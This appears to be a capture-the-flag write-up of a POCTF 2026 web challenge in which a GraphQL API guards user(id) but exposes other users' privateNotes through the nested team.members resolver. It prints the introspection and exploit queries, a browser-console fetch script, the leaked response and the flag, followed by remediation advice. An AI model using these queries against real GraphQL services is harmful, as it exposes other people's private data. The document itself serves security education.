---
event: POCTF 2026
category: Web
wave: 1
points: 97
status: solved
date: 2026-11-22
tags:
  - ctf/poctf
---

# The Shape of Query

> [!info] Challenge
> **POCTF 2026** · Web · Wave 1 · 97 pts
> A "Collaborative Research Portal" the author built and owns the IP for, offered up for free pen testing. The stated worry: *"I am most concerned about user security. Last thing we need is for researchers to start meddling with each others' stuff."* That is the goal, read something that isn't yours.

*Challenge page*

![Challenge page|700](W1-the%20shape%20of%20query_1.png)

<br>

> [!quote] Given
> - Target: `https://shape-of-query.pointeroverflowctf.com`
> - Sign in by POSTing your team token to `/session/exchange`, which sets a session cookie.
> - A GraphQL API at `/graphql` with **introspection enabled**.
> - Token note: "Bound to your team's session; another team's token won't grant you their private notes."

---

## 1 · Recon: read the schema

Introspection is on, so the schema comes for free:

```graphql
{ __schema { queryType { name } types { name fields { name args { name } } } } }
```

The shape that matters:

```
Query.me                      -> User          # the current user
Query.user(id: ID!)           -> User          # fetch a user by id
User { id, username, role, team, privateNotes } # privateNotes is the sensitive field
Team { id, name, members }                       # members -> [User]
UserRoleEnum { ADMIN, MEMBER }
```

`privateNotes` is the thing worth stealing, and `role` hints that some users are `ADMIN`.

---

## 2 · The guarded door

The obvious move is `user(id)` for every id. It doesn't work. My own id is `user_1511`, and asking for anyone else returns `null` with no error:

```graphql
query($id:ID!){ user(id:$id){ id username privateNotes } }
# id "user_1", "user_1510", "admin", ... -> { "user": null }
```

So `user(id)` enforces an authorization check: it only returns *you*. Walking IDs is a dead end. The token note ("won't grant you their private notes") is describing exactly this guard.

---

## 3 · The unguarded path

GraphQL is a graph. The same `User` object is reachable by more than one route, and the check only sits on one of them. `Team.members` returns full `User` objects, and that nested resolver never re-runs the authorization check that `user(id)` does.

Walk from yourself, to your team, to its members:

```graphql
{ me { team { name members { id username role privateNotes } } } }
```

> [!success] Response
> ```json
> {
>   "me": { "team": { "name": "Research Team 1511", "members": [
>     { "id": "user_1511",  "role": "MEMBER", "privateNotes": "Grocery list, personal reminders. Nothing worth reading." },
>     { "id": "admin_1511", "role": "ADMIN",  "privateNotes": "POCTF{81.1511.WHD4AR2RYPM24VHU.S6LBWZRJ5JWFIVPQNXIOD3BB7D}" }
>   ] } }
> }
> ```

The team has a hidden `admin_1511` member whose `privateNotes` hold the flag. `user(id)` would never have handed it over; the `team.members` traversal did.

Full browser-console version (same-origin, after signing in on the portal):

```js
const gq = (query) => fetch('/graphql', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ query }),
  credentials: 'include',
}).then(r => r.json());

gq(`{ me { team { members { username role privateNotes } } } }`).then(d => console.log(d.data.me.team.members));
```

---

## 🚩 Flag

> [!check] Solved
> `POCTF{81.1511.WHD4AR2RYPM24VHU.S6LBWZRJ5JWFIVPQNXIOD3BB7D}`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **Broken object-level authorization (BOLA / IDOR), GraphQL edition.** The same sensitive field (`privateNotes`) was reachable through two paths: `user(id) -> privateNotes` and `team -> members -> privateNotes`. Only the first was guarded.
> - In a graph API, authorization cannot live on the top-level query field alone. Every resolver that loads an object, including nested ones, needs the check. Put it on the sensitive field or the object loader, not the entry point.
> - Recon order that paid off: introspect first (the schema hands you every reachable path), find the sensitive field, then look for a second route to it when the obvious one is locked.
> - Introspection being enabled in production is itself the enabler here. Disabling it would not fix the auth bug, but it would stop an attacker reading the map for free.
> - Fix: enforce `privateNotes` only resolves for the owning viewer, apply field-level auth wherever a `User` is returned, and consider disabling introspection in prod.
> - Related: [[W2-Poisoned Well]]
